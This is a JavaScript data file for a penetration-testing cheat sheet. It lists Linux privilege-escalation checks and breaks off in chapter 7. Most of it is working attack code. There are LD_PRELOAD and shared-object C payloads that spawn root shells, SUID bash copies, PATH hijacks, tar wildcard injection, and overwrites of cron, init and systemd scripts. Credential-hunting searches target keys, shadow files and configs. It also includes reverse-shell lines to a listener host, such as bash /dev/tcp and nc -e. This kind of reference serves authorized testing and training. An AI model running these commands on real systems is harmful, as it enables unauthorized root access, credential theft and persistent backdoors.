checklist["linux_privesc"] = [
    {
        chapter: "1. Situational awareness & strategy",
        checks: [
            {
                title: "Initial awareness",
                description: "Find out who you are, your groups and whether you may use sudo.",
                code: `# 1. Who am I: user, groups and hostname
id
whoami
hostname

# 2. List what you may run with sudo
sudo -l
# 2a. No password? Check if the user may use sudo at all
sudo -v

# 3. List all users (look for users with a login shell)
cat /etc/passwd

# 4. Show the groups of all regular users (UID >= 1000)
for user in $(cat /etc/passwd | awk -F: '$3 >= 1000 {print $1}'); do echo "### Groups for $user ###"; groups $user; done
`,
                code_language: synt_bash,
            },
            {
                title: "Network information",
                description: "Interfaces, routes, neighbours and listening ports.",
                code: `# 1. Interfaces & IP addresses (multiple NICs = pivot opportunity)
ifconfig
ip a

# 2. Routing table (reachable subnets)
ip route
route

# 3. ARP table (neighbouring hosts)
ip neigh

# 4. Listening ports - services on 127.0.0.1 are only reachable locally
netstat -ntlp
ss -tulpen

# 5. Saved iptables firewall rules
cat /etc/iptables/rules.v4`,
                code_language: synt_bash,
            },
            {
                title: "Kernel & OS Information",
                description: "Kernel, distribution and architecture - needed to pick exploits.",
                code: `# 1. Kernel version and architecture
uname -a

# 2. Detailed kernel version (incl. compiler)
cat /proc/version

# 3. Distribution and release
cat /etc/os-release

# 4. CPU architecture (32/64-bit) - compile exploits to match
lscpu`,
                code_language: synt_bash,
            },
            {
                title: "Process enumeration",
                description: "Find root processes and the files they execute.",
                code: `# 1. Check processes running as root
ps aux | grep "^root"

# 2. List running processes in a tree structure
ps -ef --forest

# 3. Watch root processes every second (catches cron jobs)
watch -n 1 "ps aux | grep root"

# 4. Monitor all processes without root (pspy)
./pspy32

# Note: for each root process, check what it executes:
# - Is the file, or its directory, writable for you?
# - Does it read input (config, env vars, arguments) you control?

# - Relative paths (cd /writable/dir && ./run)? Plant a file
`,
                code_language: synt_bash,
            },
            {
                title: "Essential enumeration scripts",
                description: "Automated enumeration scripts that highlight privesc vectors.",
                code: `# 1. linpeas (-e = extra checks; red/yellow = likely privesc vector)
./linpeas_fat.sh -e

# 2. LinEnum
./LinEnum.sh

# 3. linux-exploit-suggester-2 (kernel exploits for this kernel)
./linux-exploit-suggester-2.pl

# 4. Linux Smart Enumeration (-l2 = show everything)
./lse.sh -l2

# 5. pspy - process monitor (pick the build matching the architecture)
./pspy32
./pspy64

# Tip: save the output for later review
./script | tee output.txt
`,
                code_language: synt_bash,
            },
            {
                title: "Advanced Process Monitoring",
                description: "Catch privileged activity: filtered pspy, file changes, new listeners.",
                code: `# 1. Filter pspy for root/UID 0 and interesting keywords
./pspy64 | grep -E "(uid=0|root|admin|shadow|cron)"

# 2. Watch file changes in /etc, /var/www and /opt (inotify-tools)
inotifywait -m -r /etc /var/www /opt 2>/dev/null

# 3. Watch for new listening ports
watch -n 1 "netstat -tulpn | grep LISTEN"`,
                code_language: synt_bash,
            },
        ]
    },
    {
        chapter: "2. Password mining & credential hunting",
        checks: [
            {
                title: "Search for sensitive filenames, keywords and extensions",
                description: "Grep for hard-coded credentials and find files that typically hold secrets.",
                code: `# 1. Grep for credentials from the current directory (also reports .git dirs)
find ./ -type d -name .git 2>/dev/null -printf '.git directory found in "%h"\\\\n'; grep -rEniI --color=always --exclude-dir={.git,node_modules,vendor,dist,build,.venv,venv,__pycache__,.idea} --exclude={'*.min.js','*.map','*.lock','*.svg'} '(password|passwd|pwd|passphrase|db_(host|name|user|pass|port)|conn(ection)?(_?string)?|secret[_-]?access[_-]?key|access[_-]?key([_-]?id)?|api[_-]?key|app[_-]?key|secret[_-]?key|encryption[_-]?key|signing[_-]?(secret|key)|client[_-]?secret|private[_-]?key|auth[_-]?token|access[_-]?token|refresh[_-]?token|bearer|secret|token|credentials?|auth|username|login)([^[:alnum:][:space:]]?[[:space:]]*[:=]|[^[:alnum:][:space:]][[:space:]]*,)|[a-z][a-z0-9+.-]*://[^/[:space:]]+:[^@[:space:]]+@' ./ 2>/dev/null | cut -c1-200

# Note: run it at least from these directories:
/etc
/var/www

# 2. Find files that often hold secrets (keys, configs, vaults, backups)
find / \\( -path '/snap' -o -path '/snap/*' -o -path '/usr/bin' -o -path '/usr/bin/*' -o -path '/usr/lib' -o -path '/usr/lib/*' -o -path '/usr/share/ca-certificates' -o -path '/usr/share/ca-certificates/*' -o -path '/etc/ssl' -o -path '/etc/ssl/*' -o -path '/boot' -o -path '/boot/*' \\) -prune -o \\( -type f -o -type l \\) \\( -iname 'id_rsa' -o -iname 'id_dsa' -o -iname 'id_ecdsa' -o -iname 'id_ed25519' -o -iname '*.ppk' -o -iname 'authorized_keys' -o -iname 'known_hosts' -o -iname '*.pem' -o -iname '*.key' -o -iname '*.pfx' -o -iname '*.p12' -o -iname '*.pkcs12' -o -iname '*.jks' -o -iname '*.keystore' -o -iname '*.crt' -o -iname '*.kdbx' -o -iname '*.kdb' -o -iname '*.psafe3' -o -iname '*.agilekeychain' -o -iname '.env' -o -iname '.env.*' -o -iname '*.env' -o -iname 'wp-config.php' -o -iname 'config.php' -o -iname 'settings.py' -o -iname 'local_settings.py' -o -iname 'web.config' -o -iname 'application*.properties' -o -iname 'application*.yml' -o -iname 'secrets*.y*ml' -o -iname 'credentials*.y*ml' -o -iname '.netrc' -o -iname '.pgpass' -o -iname '.my.cnf' -o -iname '.git-credentials' -o -iname '.npmrc' -o -iname '.pypirc' -o -iname '.dockercfg' -o -iname 'config.json' -o -iname 'credentials' -o -iname 'kubeconfig' -o -iname '*.kubeconfig' -o -iname '.boto' -o -iname '*.ovpn' -o -iname '*.rdp' -o -iname '*.tfstate' -o -iname '*.tfstate.backup' -o -iname '*.tfvars' -o -iname 'vault-*' -o -iname '*history' -o -iname '.*_history' -o -iname 'shadow' -o -iname 'passwd' -o -iname '.htpasswd' -o -iname 'htpasswd' -o -iname '*.bak' -o -iname '*.old' -o -iname '*.orig' -o -iname '*.backup' -o -iname '*.sql' -o -iname '*.sqlite' -o -iname '*.sqlite3' -o -iname '*.db' -o -iname '*.dump' \\) -printf '%p\\n' 2>/dev/null
`,
                code_language: synt_bash,
            },
            {
                title: "File & Directory Enumeration",
                description: "Spot home and app directories with content, shell history and unusual mounts.",
                code: `# 1. Files per home dir, /opt, /var/www + readable shell history
printf '\\033[1m===== Files & Directories =====\\033[0m\\n'; { awk -F: '{print $6; print $6"/Documents"; print $6"/Downloads"; print $6"/Desktop"}' /etc/passwd; echo /opt; echo /var/www/html; } | sort -u | while read -r p; do case "$p" in /|/dev|/proc|/run|/run/*|/bin|/sbin|/usr/bin|/usr/sbin|/var/log|/var/log/*|/var/backups|/var/backups/*|/var/lib|/var/lib/*|/nonexistent*) continue;; esac; [ -d "$p" ]||continue; f=$(find "$p" -type f 2>/dev/null|wc -l); d=$(find "$p" -mindepth 1 -type d 2>/dev/null|wc -l); if [ $((f+d)) -gt 0 ]; then printf '\\033[32m[+] %s files and %s directories found on path: %s\\033[0m\\n' "$f" "$d" "$p"; else printf '\\033[31m[-] %s files and %s directories found on path: %s\\033[0m\\n' "$f" "$d" "$p"; fi; done; printf '\\n\\033[1m===== User File Content =====\\033[0m\\n'; awk -F: '{print $6}' /etc/passwd|sort -u|while read -r h; do case "$h" in /|/dev|/proc|/run|/run/*|/bin|/sbin|/usr/bin|/usr/sbin|/var/log|/var/log/*|/var/backups|/var/backups/*|/var/lib|/var/lib/*|/nonexistent*) continue;; esac; for f in .bashrc .profile .bash_history; do [ -s "$h/$f" ]&&[ -r "$h/$f" ]&&printf '\\033[32m[+] %s lines of content in: %s/%s\\033[0m\\n' "$(wc -l <"$h/$f" 2>/dev/null)" "$h" "$f"; done; done

# 2. List mounts without virtual filesystems (look for unusual ones)
df -h | grep -v "tmpfs\\|proc\\|sysfs\\|devtmpfs\\|cgroup"`,
                code_language: synt_bash,
            },
            {
                title: "Mail Content",
                description: "Read the mailbox of the current user - mails often contain credentials.",
                code: `# 1. Read your mailbox - a must when SMTP (port 25) runs
cat /var/mail/$(whoami)
cat /var/spool/mail/$(whoami)`,
                code_language:
                synt_bash,
            },
            {
                title: "Unix sockets - find & read",
                description: "Find and read non-default Unix sockets. Run: python3 script.py [--list-only | <socket>]",
                code: `#!/usr/bin/env python3
"""Find non-default Unix sockets, pick one, read it (incl. SCM_RIGHTS FDs)."""
import argparse, array, fnmatch, os, socket, stat, sys

DEFAULTS = ["/run/systemd/*", "/run/udev/*", "/run/dbus/*", "/var/run/dbus/*",
            "/run/user/*", "/dev/log", "/run/initctl", "/run/lvm/*",
            "/run/dmeventd-*", "/run/mdadm/*", "/run/rpcbind.sock"]
SCAN = ["/run", "/var/run", "/tmp", "/dev", "/var/lib"]
PRUNE = {"/proc", "/sys"}
TYPES = {"0001": socket.SOCK_STREAM, "0002": socket.SOCK_DGRAM, "0005": socket.SOCK_SEQPACKET}
LABEL = {socket.SOCK_STREAM: "STREAM", socket.SOCK_DGRAM: "DGRAM", socket.SOCK_SEQPACKET: "SEQPACKET"}


def proc_unix():
    types = {}
    try:
        with open("/proc/net/unix") as f:
            next(f, None)
            for line in f:
                p = line.split()
                if len(p) >= 8 and p[-1].startswith("/"):
                    types[p[-1]] = TYPES.get(p[4])
    except OSError:
        pass
    return types


def walk(paths):
    found = set()
    for root in paths:
        for dp, dns, fns in os.walk(root, onerror=lambda e: None, followlinks=False):
            dns[:] = [d for d in dns if os.path.join(dp, d) not in PRUNE]
            for n in fns:
                f = os.path.join(dp, n)
                try:
                    if stat.S_ISSOCK(os.lstat(f).st_mode):
                        found.add(f)
                except OSError:
                    pass
    return found


def discover(paths, include_default):
    allp = proc_unix()
    for p in walk(paths):
        allp.setdefault(p, None)
    out = []
    for path, t in sorted(allp.items()):
        if not include_default and any(fnmatch.fnmatch(path, g) for g in DEFAULTS):
            continue
        out.append({"path": path, "r": os.access(path, os.R_OK),
                    "w": os.access(path, os.W_OK), "type": t})
    return out


def connect(path, timeout, pref=None):
    order = ([pref] if pref else []) + [t for t in (socket.SOCK_STREAM, socket.SOCK_SEQPACKET, socket.SOCK_DGRAM) if t != pref]
    err = None
    for t in order:
        s = socket.socket(socket.AF_UNIX, t)
        s.settimeout(timeout)
        try:
            s.connect(path)
            return s, t
        except OSError as e:
            err, _ = e, s.close()
    raise err


def recv_fds(s, max_fds, bufsize):
    fds = array.array("i")
    msg, anc, flags, _ = s.recvmsg(bufsize, socket.CMSG_SPACE(max_fds * fds.itemsize))
    if flags & socket.MSG_CTRUNC:
        print("WARN: ancillary data truncated; raise --max-fds", file=sys.stderr)
    for lvl, typ, data in anc:
        if lvl == socket.SOL_SOCKET and typ == socket.SCM_RIGHTS:
            fds.frombytes(data[:len(data) - len(data) % fds.itemsize])
    return msg, list(fds)


def read_fd(fd, chunk):
    buf, off, seek = [], 0, True
    while True:
        try:
            d = os.pread(fd, chunk, off) if seek else os.read(fd, chunk)
        except OSError:
            if seek:
                seek = False; continue
            raise
        if not d:
            break
        buf.append(d); off += len(d)
    return b"".join(buf)


def read_socket(path, a, pref=None):
    print(f"[*] connecting {path}")
    try:
        s, t = connect(path, a.timeout, pref)
    except OSError as e:
        print(f"ERR connect: {e}", file=sys.stderr); return 1
    print(f"[*] connected {LABEL.get(t, '?')}")
    try:
        try:
            msg, fds = recv_fds(s, a.max_fds, a.msg_bufsize)
        except socket.timeout:
            print("ERR: timed out (socket sent nothing)", file=sys.stderr); return 1
        except OSError as e:
            print(f"ERR recvmsg: {e}", file=sys.stderr); return 1
        print("MSG:", msg.decode(errors="replace"))
        if not fds:
            print("no FDs received"); return 0
        print(f"got {len(fds)} FD(s): {fds}")
        for fd in fds:
            try:
                c = read_fd(fd, a.read_chunk)
                print(f"\\n--- fd {fd} ({len(c)} bytes) ---\\n{c.decode(errors='replace')}")
            except OSError as e:
                print(f"ERR read fd {fd}: {e}", file=sys.stderr)
            finally:
                try: os.close(fd)
                except OSError: pass
        return 0
    finally:
        s.close()


def pick(socks):
    print(f"\\nreadable: {sum(s['r'] for s in socks)}  writable: {sum(s['w'] for s in socks)}  total: {len(socks)}\\n")
    for i, s in enumerate(socks):
        fl = ("r" if s["r"] else "-") + ("w" if s["w"] else "-")
        print(f"[{i:>3}] {fl}  {s['path']}  [{LABEL.get(s['type'], '?')}]")
    if not socks:
        return None
    while True:
        try:
            raw = input("\\npick number (q to quit): ").strip()
        except EOFError:
            return None
        if raw.lower() in ("q", "quit", "exit"):
            return None
        if raw.isdigit() and 0 <= int(raw) < len(socks):
            return socks[int(raw)]
        print("  invalid")


def main(a):
    if a.socket_path:
        return read_socket(a.socket_path, a)
    socks = discover(a.search_path or SCAN, a.include_default)
    chosen = pick(socks)
    if a.list_only or chosen is None:
        return 0
    if not chosen["w"]:
        print("[!] no write perm; connect will likely fail")
    return read_socket(chosen["path"], a, chosen["type"])


def parse_args(argv=None):
    p = argparse.ArgumentParser(description="Discover Unix sockets and read one (incl. SCM_RIGHTS FDs).")
    p.add_argument("socket_path", nargs="?", help="connect directly; omit to scan+pick")
    p.add_argument("--search-path", action="append", metavar="DIR", help=f"scan dir (repeatable); default: {' '.join(SCAN)}")
    p.add_argument("--include-default", action="store_true", help="also show systemd/dbus/udev/etc sockets")
    p.add_argument("--list-only", action="store_true", help="list only, don't connect")
    p.add_argument("--timeout", type=float, default=3.0)
    p.add_argument("--max-fds", type=int, default=64)
    p.add_argument("--msg-bufsize", type=int, default=4096)
    p.add_argument("--read-chunk", type=int, default=65536)
    return p.parse_args(argv)


if __name__ == "__main__":
    sys.exit(main(parse_args()))`,
                code_language: synt_python,
            },
        ]
    },
    {
        chapter: "3. Sudo exploitation",
        checks:
            [
                {
                    title: "Sudo enumeration",
                    description: "Sudo rights, recent sudo usage and the sudo version.",
                    code: `# 1. What may you run with sudo? Check each binary on GTFOBins
sudo -l

# 2. Recent sudo usage (needs read access to auth.log)
cat /var/log/auth.log | grep sudo

# 3. Sudo version - check for CVEs (e.g. CVE-2021-3156)
sudo -V`,
                    code_language: synt_bash,
                },
                {
                    title: "Abusing a sudo binary",
                    description: "Escalate via a binary you may run with sudo.",
                    code: `# 1. Look the binary up on GTFOBins (Sudo section)
https://gtfobins.org/
                
# 2. Custom binary or script? Check for:
# - Vulnerable versions (incl. imported libraries)
# - Shell escapes (editor, pager, ...)
# - Calls to other programs (strace/ltrace)
# - Whether you can:
#   - Overwrite the binary
#   - Write to its directory
#   - Load a malicious config (e.g. needrestart loads a Perl config)`,
                    code_language: synt_bash,
                },
                {
                    title: "SUDO configuration analysis",
                    description: "Read the sudoers rules and options (e.g. env_keep).",
                    code: `# 1. Sudoers file (usually needs root)
cat /etc/sudoers

# 2. Custom rules in /etc/sudoers.d/
find /etc/sudoers.d/ -type f -exec cat {} \\; 2>/dev/null`,
                    code_language: synt_bash,
                },
                {
                    title: "LD_PRELOAD Exploitation",
                    description: "Abuse env_keep+=LD_PRELOAD to load your library as root.",
                    code: `# Requirements:
# - env_keep+=LD_PRELOAD in sudoers
# - You may run at least one command with sudo
# - Real UID equals effective UID (else LD_PRELOAD is ignored)

# 1. Check for env_keep+=LD_PRELOAD
sudo -l | grep "LD_PRELOAD"

# OPTION 1: library that spawns a root shell

# --- START --- #
cat > /tmp/preload.c << EOF
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
void _init() {
  unsetenv("LD_PRELOAD");
  setgid(0);
  setuid(0);
  system("/bin/bash -p");
}
EOF
# --- END --- #
# Compile it:
gcc -fPIC -shared -nostartfiles -o /tmp/preload.so /tmp/preload.c

# Run an allowed sudo command with the library:
sudo LD_PRELOAD=/tmp/preload.so <allowed_command>

# OPTION 2: library that creates a SUID bash
# --- START --- #
cat > /tmp/preload.c << EOF
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
void _init() {
  unsetenv("LD_PRELOAD");
  system("cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash");
}
EOF
# --- END --- #
# Compile it:
gcc -fPIC -shared -nostartfiles -o /tmp/preload.so /tmp/preload.c

# Run an allowed sudo command with the library:
sudo LD_PRELOAD=/tmp/preload.so <allowed_command>
/tmp/rootbash -p
`,
                    code_language: synt_bash,
                },
            ]
    },
    {
        chapter: "4. SUID/SGID binaries & capabilities",
        checks:
            [
                {
                    title: "Finding SUID/ SGID binaries",
                    description: "List SUID/SGID binaries and check the unusual ones on GTFOBins.",
                    code: `# 1. SUID binaries (run as the owner), newest first
find / -perm -4000 -type f -printf '%T+ %p\\n' 2>/dev/null | sort -r

# 2. SGID binaries (run as the group), newest first
find / -perm -2000 -type f -printf '%T+ %p\\n' 2>/dev/null | sort -r

# 3. SUID (red) and SGID (yellow) in one list, newest first
{ find / -type f -perm -4000 -printf '\\033[1;31mSUID:\\033[0m %T+ %p\\n' 2>/dev/null | sort -t' ' -k2 -r; find / -type f -perm -2000 ! -perm -4000 -printf '\\033[1;33mSGID:\\033[0m %T+ %p\\n' 2>/dev/null | sort -t' ' -k2 -r; }

# 4. Find doas.conf - doas is a sudo alternative (who may run what)
# Reference: https://exploit-notes.hdks.org/exploit/linux/privilege-escalation/doas/
find / -iname doas.conf 2> /dev/null`,
                    code_language: synt_bash,
                },
                {
                    title: "File capabilities exploitation",
                    description: "Find binaries with capabilities such as cap_setuid and abuse them.",
                    code: `# Note: capabilities give a binary specific root powers without SUID
# 1. Find all binaries with capabilities
getcap -r / 2>/dev/null

# Dangerous capabilities:
# CAP_SETUID - change UID (instant root)
# CAP_DAC_OVERRIDE - bypass read/write/execute checks
# CAP_DAC_READ_SEARCH - read any file
# CAP_SYS_ADMIN - practically root
# CAP_NET_RAW - packet sniffing
# CAP_CHOWN - change file ownership
# +ep = capability is active whenever the binary runs

# 2. Exploit cap_setuid, e.g.:
# 2a. python with cap_setuid+ep
/usr/bin/python -c 'import os; os.setuid(0); os.system("/bin/bash")'

# 2b. perl with cap_setuid+ep
/usr/bin/perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/bash";'

# Note: other binaries - check GTFOBins (Capabilities) or the binary's -h`,
                    code_language: synt_bash,
                },
                {
                    title: "Shared object injection",
                    description: "Plant a missing .so that a SUID binary loads.",
                    code: `# Requirements:
# - A SUID binary loads a .so file that does not exist
# - You can write to the directory of that .so
                
# 1. Find the missing .so (look for 'No such file')
strace /path/to/suid/binary 2>&1 | grep -i -E "open|access|no such file"

# 1a. Alternative: ltrace (also shows dlopen calls)
ltrace /path/to/suid/binary 2>&1 | grep -i -E "open|access|dlopen"

# 2. Write the malicious .so source (creates a SUID bash)
# --- START --- #
cat > /tmp/evil.c << EOF
#include <stdio.h>
#include <stdlib.h>

static void inject() __attribute__((constructor));

void inject() {
    system("cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash && /tmp/rootbash -p");
}
EOF
# --- END --- #
# Compile it:
gcc -shared -fPIC -o /path/to/missing.so /tmp/evil.c

# 3. Run the SUID binary - it loads your .so
/path/to/suid/binary

# 4. Start the root shell
/tmp/rootbash -p`,
                    code_language: synt_bash,
                },
                {
                    title: "One-liners to Hunt for Vulnerable SUID Binaries",
                    description: "One-liners that flag SUID binaries calling other programs.",
                    code: `# 1. SUID binaries containing 'system(' (run shell commands)
for suid in $(find / -type f -perm -4000 2>/dev/null); do strings $suid | grep -i "system(" && echo "System call found in $suid"; done

# 2. SUID binaries importing system/exec/fork (objdump)
for suid in $(find / -type f -perm -4000 2>/dev/null); do objdump -T $suid 2>/dev/null | grep -E "system|exec|fork|bash" && echo "Vulnerable import in $suid"; done

# 3. SUID binaries calling programs by relative name
for suid in $(find / -type f -perm -4000 2>/dev/null); do strings $suid | grep -E "^[a-zA-Z0-9_-]{1,30}$" | sort -u | xargs which 2>/dev/null | grep -v "^/"; done

# 4. All SUID binaries - investigate the non-default ones
find / -type f -perm -4000

# Note: run strings on custom ones - look for calls without a full path`,
                    code_language: synt_bash,
                },
                {
                    title: "Environment Variable Exploitation",
                    description: "PATH hijack when a SUID binary calls a program by relative name.",
                    code: `# Requirements:
# - A SUID binary calls a program by relative name
# - You control the PATH variable

# 1. Look for program names in the binary
strings /usr/local/bin/suid-binary

# 2. Confirm which programs it executes (execve)
strace -v -f -e execve /usr/local/bin/suid-binary 2>&1 | grep exec

# 2a. Alternative: ltrace (system/exec/popen calls)
ltrace /usr/local/bin/suid-binary 2>&1 | grep -E "system|exec|popen"

# 3. Put /tmp first in PATH
export PATH=/tmp:$PATH

# 4. Create a payload named after the called program
cat > /tmp/program_name << EOF
#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod +s /tmp/rootbash
EOF
chmod +x /tmp/program_name

# 5. Run the SUID binary - it executes your payload
/usr/local/bin/suid-binary

# 6. Start the root shell
/tmp/rootbash -p`,
                    code_language: synt_bash,
                },
                {
                    title: "Abusing Shell Features (Bash < 4.2-048) & Bash debugging mode",
                    description: "Hijack commands of a SUID binary via old bash features.",
                    code: ``,
                    code_language: synt_bash,
                    command_list: [
                        {
                            "description": "Exported function (Bash < 4.2-048)",
                            "command": `# 1. Check the bash version (must be < 4.2-048)
bash --version

# 2. Create a function named after the full path the binary calls
function /usr/sbin/service { /bin/bash -p; }

# 3. Export it so the SUID binary inherits it
export -f /usr/sbin/service

# 4. Run the SUID binary - it calls your function
/usr/local/bin/suid-binary`
                        },
                        {
                            "description": "Bash debugging mode (Bash < 4.4)",
                            "command": `# 1. PS4 runs as root in xtrace mode - creates a SUID bash
env -i SHELLOPTS=xtrace PS4='$(cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash)' /usr/local/bin/suid-binary

# 2. Start the root shell
/tmp/rootbash -p`
                        },
                    ],
                },
            ]
    },
    {
        chapter: "5. Cron jobs & systemd timers",
        checks:
            [
                {
                    title: "Cron jobs & systemd timers enumeration",
                    description: "Find cron jobs and systemd timers that run as root.",
                    code: `# 1. Active systemd timers (units in /etc/systemd/system/)
systemctl list-timers
                    
# 2. Catch jobs as they run (pspy)
./pspy32

# 3. Your crontab and the system-wide cron files
crontab -l
ls -alh /var/spool/cron/
ls -al /etc/ | grep cron
ls -al /etc/cron*
cat /etc/crontab
find /etc/cron* -type f -readable 2>/dev/null

# 4. Crontab of every user (usually needs root)
for user in $(cat /etc/passwd | cut -f1 -d':'); do echo "### Crontabs for $user ####"; crontab -u $user -l 2>/dev/null; done

# 5. All systemd timers and their unit files
systemctl list-timers --all
find /etc/systemd/system -type f -name "*.timer" -ls 2>/dev/null
find /usr/lib/systemd/system -type f -name "*.timer" -ls 2>/dev/null

# 6. Programs in /etc/crontab that are writable for you
find $(cat /etc/crontab | grep -v "#" | grep -v "^$" | awk '{print $NF}' 2>/dev/null) -writable 2>/dev/null`,
                    code_language: synt_bash,
                },
                {
                    title: "File Overwrite Attack",
                    description: "Overwrite a writable script that a root cron job runs.",
                    code: `# Requirements:
# - A cron job runs as root
# - You can write to the script it runs

# 1. Overwrite the script with a SUID bash payload
echo '#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod +s /tmp/rootbash' > /path/to/overwritable/script

# 2. Make it executable
chmod +x /path/to/overwritable/script

# 3. Wait for the cron job, then start the root shell
/tmp/rootbash -p
`,
                    code_language: synt_bash,
                },
                {
                    title: "PATH Variable Attack",
                    description: "Plant a program in PATH when a root cron job calls it by relative name.",
                    code: `# Requirements:
# - A cron job runs as root
# - It calls a program by relative name
# - You can write to a directory in its PATH

# Example (tar without full path):
* * * * * root tar czf /tmp/backup.tar.gz /home/user/*

# Exploitation:

# --- START --- #
# 1. Create the payload in the writable PATH dir (name it like the program)
echo '#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod +s /tmp/rootbash' > /home/user/tar

# 2. Make it executable
chmod +x /home/user/tar

# 3. Wait for the cron job, then start the root shell
/tmp/rootbash -p
# --- END --- #

`,
                    code_language: synt_bash,
                },
                {
                    title: "Wildcard Injection Attack",
                    description: "Inject options via filenames when a root cron job uses a wildcard (e.g. tar *).",
                    code: ``,
                    code_language: synt_bash,
                    command_list: [
                        {
                            "description": "tar checkpoint - SUID bash",
                            "command": `# Requirements:
# - A cron job runs as root
# - It uses a wildcard in a dir you can write to (tar czf x.tgz *)

# Example of a vulnerable script:
#!/bin/sh
cd /home/user
tar czf /tmp/backup.tar.gz *

# Exploitation:
# 1. Create the payload in the wildcard directory
echo '#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod +s /tmp/rootbash' > /home/user/runme.sh
chmod +x /home/user/runme.sh

# 2. Create files named like tar options (--checkpoint)
touch /home/user/--checkpoint=1
touch /home/user/--checkpoint-action=exec=sh\\ runme.sh

# 3. Wait for the cron job, then start the root shell
/tmp/rootbash -p`
                        },
                        {
                            "description": "tar checkpoint - reverse shell",
                            "command": `# 1. Reverse shell payload + checkpoint files (start a listener first)
echo 'bash -i >& /dev/tcp/{{LHOST}}/{{LPORT}} 0>&1' > shell.sh
chmod +x shell.sh
touch "/home/user/--checkpoint-action=exec=sh shell.sh"
touch /home/user/--checkpoint=1`
                        },
                        {
                            "description": "Other injectable flags (tar, rsync, chown)",
                            "command": `# tar - run a program as compressor
touch /home/user/--use-compress-program='nc 10.10.10.10 4444 -e /bin/bash'

# rsync - run a script as remote shell
touch /home/user/-e sh\\ shell.sh

# chown - copy the owner of a file you control
touch /home/user/--reference=shell.sh`
                        },
                    ],
                },
                {
                    title: "Git cron privilege escalation",
                    description: "Push a payload to a repository whose script a root cron job runs.",
                    code: `# Requirements:
- Write access to a Git repository via restricted git-shell
- SSH key allowing push access
- Root-owned cronjob executing a script from the repository

# Reference:
- PG-practice box: hunit

# Description:
A low-privileged user can push changes to a Git repository that is trusted and executed by a root cronjob. Modified scripts are executed as root, leading to privilege escalation.

# Exploitation:
# 1. Clone the repository (locally or over SSH with the key)
git clone /within/.git/folder
GIT_SSH_COMMAND='ssh -i git_rsa -p 43022' git clone git@192.168.204.125:/git-server

# 2. Add a payload to the script root executes (e.g. backup.sh):
cp /bin/bash /tmp/rootbash
chmod +s /tmp/rootbash

# 3. Commit and push
GIT_SSH_COMMAND='ssh -i git_rsa -p 43022' git add .
GIT_SSH_COMMAND='ssh -i git_rsa -p 43022' git commit -m "Modified backup.sh"
GIT_SSH_COMMAND='ssh -i git_rsa -p 43022' git push origin HEAD

# 4. Wait for the cron job, then start the root shell
/tmp/rootbash -p`,
                    code_language: synt_bash,
                }
            ]
    },
    {
        chapter: "6. Services & startup scripts",
        checks:
            [
                {
                    title: "List all Services and Processes",
                    description: "Listening services and their processes - local-only services are worth a look.",
                    code: `# 1. Listening TCP ports with process names
netstat -ntlp

# 2. Alternative: all listening sockets
netstat -ano | grep -i listen
`,
                    code_language: synt_bash,
                },
                {
                    title: "Identifying Vulnerable Startup Scripts",
                    description: "Find writable init scripts, systemd units and profile scripts.",
                    code: `# 1. Writable init scripts and systemd units
find /etc/init.d -writable 2>/dev/null
find /etc/rc.d -writable 2>/dev/null
find /etc/rc.d/init.d -writable 2>/dev/null
find /etc/init -writable 2>/dev/null
find /etc/systemd/system -writable 2>/dev/null
find /usr/lib/systemd/system -writable 2>/dev/null

# 2. Writable profile scripts (run at every login)
find /etc/profile.d -writable 2>/dev/null
find /etc/profile -writable 2>/dev/null
find /etc/bash.bashrc -writable 2>/dev/null
 
# 3. SUID files in init/rc directories
find / -perm -u+s -type f -exec ls -la {} \\; 2>/dev/null | grep -E "\\/etc\\/(init|rc)"

# 4. Service units that run as root
grep -r "User=root\\|UID=0" /etc/systemd/system/ /usr/lib/systemd/system/ 2>/dev/null`,
                    code_language: synt_bash,
                },
                {
                    title: "Script Modification Attack",
                    description: "Abuse a writable init script, profile script or systemd directory.",
                    code: ``,
                    code_language: synt_bash,
                    command_list: [
                        {
                            "description": "Writable init script",
                            "command": `# 1. Back up the original (restore it afterwards)
cp /etc/init.d/vulnerable_script /tmp/backup

# 2. Prepend a SUID bash payload, keep the original content
cat > /etc/init.d/vulnerable_script << EOF
#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod +s /tmp/rootbash
# Original script follows
$(cat /tmp/backup)
EOF

# 3. Make it executable
chmod +x /etc/init.d/vulnerable_script`
                        },
                        {
                            "description": "Writable profile script (reverse shell)",
                            "command": `# 1. Add a reverse shell - triggers when a user logs in
echo 'bash -i >& /dev/tcp/{{LHOST}}/{{LPORT}} 0>&1' >> /etc/profile.d/shell.sh
chmod +x /etc/profile.d/shell.sh`
                        },
                        {
                            "description": "Malicious systemd service",
                            "command": `# 1. Create a service (needs write access to /etc/systemd/system)
cat > /etc/systemd/system/privesc.service << EOF
[Unit]
Description=Privilege Escalation Service

[Service]
Type=simple
User=root
ExecStart=/bin/bash -c 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash'
Restart=no

[Install]
WantedBy=multi-user.target
EOF

# 2. Enable and start it (needs sudo rights for systemctl)
sudo systemctl enable privesc.service
sudo systemctl start privesc.service

# 3. In the root shell (/tmp/rootbash -p): switch fully to UID/GID 0
python -c 'import os; os.setuid(0); os.setgid(0); os.system("/bin/bash")' #You can also use python3 with the same command if its present instead`
                        },
                    ],
                },
                {
                    title: "One-liners to Identify Service Vulnerabilities",
                    description: "Writable unit files, files opened by root and writable PATH dirs.",
                    code: `# 1. Service unit files writable for you
find /etc/systemd/system /lib/systemd/system -writable 2>/dev/null

# 2. Writable files opened by root processes (lsof)
lsof -u root | grep REG | grep -v "mem" | grep -v "txt" | grep -v "cwd" | grep -v 'kernel' | awk '{print $9}' | xargs -I{} ls -la {} 2>/dev/null | grep -v "^l" | grep "^.rw"

# 3. Writable files in your PATH directories
for p in $(echo $PATH | tr ":" " "); do find $p -writable -type f 2>/dev/null; done`,
                    code_language: synt_bash,
                },
            ]
    },
    {
        chapter: "7. File permissions",
        checks:
            [
                {
                    title: "Find most recently Readable/Writable Files and Directories",
                    description: "Readable/writable files and directories, newest first.",
                    code: `# 1. Readable files, newest first (system dirs excluded)
